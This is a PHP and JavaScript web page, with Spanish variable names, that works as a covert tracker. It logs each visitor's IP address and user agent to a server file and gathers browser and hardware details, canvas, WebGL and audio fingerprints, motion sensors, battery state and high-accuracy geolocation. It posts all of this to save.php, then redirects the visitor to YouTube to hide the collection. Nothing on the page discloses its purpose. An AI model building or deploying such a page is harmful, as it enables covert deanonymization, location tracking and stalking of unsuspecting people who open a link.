<?php
$ip = isset($_SERVER['HTTP_CF_CONNECTING_IP']) ? $_SERVER['HTTP_CF_CONNECTING_IP'] : $_SERVER['REMOTE_ADDR'];
$ua = $_SERVER['HTTP_USER_AGENT'];
$date = date('Y-m-d H:i:s');
$log = "=== Nueva visita: $date ===\nIP: $ip\nUA: $ua\n";
file_put_contents('/var/www/html/tracker/log.txt', $log, FILE_APPEND);
?>
<!DOCTYPE html>
<html>
<head><meta name="viewport" content="width=device-width, initial-scale=1"></head>
<body style="background:black;margin:0;">
<script>
var data = {};
data.idioma = navigator.language;
data.idiomas = navigator.languages ? navigator.languages.join(', ') : 'N/A';
data.plataforma = navigator.platform;
data.cookies = navigator.cookieEnabled;
data.online = navigator.onLine;
data.puntos_tactiles = navigator.maxTouchPoints;
data.nucleos_cpu = navigator.hardwareConcurrency;
data.ram = navigator.deviceMemory ? navigator.deviceMemory + ' GB' : 'N/A';
data.resolucion = screen.width + 'x' + screen.height;
data.pixel_ratio = window.devicePixelRatio;
data.orientacion = screen.orientation ? screen.orientation.type : 'N/A';
data.zona_horaria = Intl.DateTimeFormat().resolvedOptions().timeZone;
data.hora_local = new Date().toString();
if(navigator.connection){
    data.tipo_conexion = navigator.connection.effectiveType;
    data.velocidad = navigator.connection.downlink + ' Mbps';
    data.rtt = navigator.connection.rtt + ' ms';
}
try {
    var canvas = document.createElement('canvas');
    canvas.width = 200; canvas.height = 50;
    var ctx = canvas.getContext('2d');
    ctx.fillStyle = '#f60'; ctx.fillRect(125,1,62,20);
    ctx.fillStyle = '#069'; ctx.font = '15px Arial';
    ctx.fillText('fingerprint', 2, 15);
    data.canvas_fp = canvas.toDataURL().slice(-80);
} catch(e){ data.canvas_fp = 'N/A'; }
try {
    var gl = document.createElement('canvas').getContext('webgl');
    var ext = gl.getExtension('WEBGL_debug_renderer_info');
    data.gpu = gl.getParameter(ext.UNMASKED_RENDERER_WEBGL);
    data.gpu_vendor = gl.getParameter(ext.UNMASKED_VENDOR_WEBGL);
} catch(e){ data.gpu = 'N/A'; }
try {
    var actx = new (window.AudioContext || window.webkitAudioContext)();
    data.audio_hz = actx.sampleRate + ' Hz';
    data.audio_canales = actx.destination.maxChannelCount;
    actx.close();
} catch(e){ data.audio_hz = 'N/A'; }
if(performance.memory){
    data.memoria_usada = Math.round(performance.memory.usedJSHeapSize/1048576) + ' MB';
}
window.addEventListener('devicemotion', function(e){
    if(e.acceleration){
        data.accel_x = e.acceleration.x;
        data.accel_y = e.acceleration.y;
        data.accel_z = e.acceleration.z;
    }
}, {once:true});
window.addEventListener('deviceorientation', function(e){
    data.orient_alpha = e.alpha;
    data.orient_beta = e.beta;
    data.orient_gamma = e.gamma;
}, {once:true});
if(navigator.getBattery){
    navigator.getBattery().then(function(b){
        data.bateria = Math.round(b.level*100)+'%';
        data.cargando = b.charging ? 'Si' : 'No';
        obtenerUbicacion();
    });
} else { obtenerUbicacion(); }
function obtenerUbicacion(){
    navigator.geolocation.getCurrentPosition(function(pos){
        data.lat = pos.coords.latitude;
        data.lon = pos.coords.longitude;
        data.altitud = pos.coords.altitude ? pos.coords.altitude+' m' : 'N/A';
        data.precision = pos.coords.accuracy+' metros';
        enviar();
    }, function(){ enviar(); }, {enableHighAccuracy:true, timeout:10000});
}
function enviar(){
    fetch('save.php',{
        method:'POST',
        headers:{'Content-Type':'application/json'},
        body:JSON.stringify(data)
    }).then(function(){ window.location='https://www.youtube.com'; });
}
</script>
</body>
</html>
